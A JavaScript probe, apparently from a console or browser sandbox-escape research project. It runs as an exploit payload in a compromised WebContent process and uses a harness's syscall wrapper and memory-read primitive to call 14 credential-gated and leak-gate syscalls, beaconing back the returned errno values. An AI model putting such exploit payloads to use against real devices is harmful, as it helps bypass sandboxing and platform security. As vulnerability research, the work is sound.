// p925 -- credential syscall sweep from WebContent (bench hex0x42424242, 2026-12-19).
//
// SESSION_2026-12-14 section 5 closed the credential-gated group (12 syscalls) on the
// basis of uid 1 and is_in_sandbox 1 matching the game process. The erratum of section 2f
// noted that uid and the sandbox flag do not read capability bits; none of the 12 was
// called from WebContent. This probe calls each one with zero arguments and reads errno,
// settling the closure with [M] data. Also calls 397 and 607 (the two leak gates).
//
// Every call uses zero arguments (the same shape the game-process sweep used). The errno
// is read via __error() only after a -1 return (the errno-after-minus1 rule).
//
// CRASH_CLASS: LOW -- every call is read-only with zeros. The game process gets EPERM or
// EACCES for each; WebContent should get the same or worse.
//
// usage: install as payload.js; dry-run: node tools/tests/test_p925_credential_syscalls_logic.js
'use strict';

function p925_run() {
  const T = native_context.targets;
  const R = globalThis.POC_ROUND || 0;
  if (R === 0) globalThis.POC_ROUNDS = 2;

  if (!globalThis.P925) {
    globalThis.P925 = {
      // the 12 credential-gated syscalls from section 5
      CRED_SYSCALLS: [547, 559, 572, 586, 587, 599, 600, 603, 604, 611, 613, 618],
      // the two leak-gate syscalls from the erratum
      LEAK_SYSCALLS: [397, 607],
      done: false,
    };
  }
  const K = globalThis.P925;
  const P = globalThis.POC_PREV || [];
  const sc = (id, args, tag) => ({ rax: id, address: T.syscall_wrapper, args: args || [0, 0, 0, 0, 0, 0], tag });
  const err = (tag) => ({ address: T.errno_fn, args: [], tag: tag || 'errno' });
  const code = (ret, e) => {
    const r = typeof ret === 'bigint' ? BigInt.asIntN(64, ret) : ret;
    return (r === -1 || r === -1n) ? String(e) : '0';
  };

  if (R === 0) {
    // Round 0: call all 14 syscalls, each followed by __error()
    const calls = [];
    const all = K.CRED_SYSCALLS.concat(K.LEAK_SYSCALLS);
    for (const id of all) {
      calls.push(sc(id, [0, 0, 0, 0, 0, 0], 'sys' + id));
      calls.push(err('e' + id));
    }
    return calls;
  }

  if (R === 1) {
    // Round 1: read the results and emit beacons
    const all = K.CRED_SYSCALLS.concat(K.LEAK_SYSCALLS);
    const lines = [];
    // P[0] = getpid; then pairs: P[1]=sys547 ret, P[2]=errno ptr, P[3]=sys559 ret, ...
    for (let i = 0; i < all.length; i++) {
      const retIdx = 1 + i * 2;
      const errIdx = 2 + i * 2;
      const ret = P[retIdx] !== undefined ? Number(BigInt.asIntN(64, P[retIdx])) : -99;
      let e = 0;
      if (ret === -1 && P[errIdx] !== undefined) {
        try { e = read32(Number(P[errIdx])); } catch (x) { e = -1; }
      }
      lines.push('sys' + all[i] + '=' + ret + (ret === -1 ? '|e' + all[i] + '=' + e : ''));
    }
    // Split into two beacons to avoid truncation
    const half = Math.ceil(lines.length / 2);
    beacon('P925_A', lines.slice(0, half).join('|'));
    beacon('P925_B', lines.slice(half).join('|'));
    K.done = true;
    return [err()];
  }

  return [err()];
}

globalThis.poc_run = p925_run;
globalThis.poc_done = function() {
  return !!(globalThis.P925 && globalThis.P925.done);
};
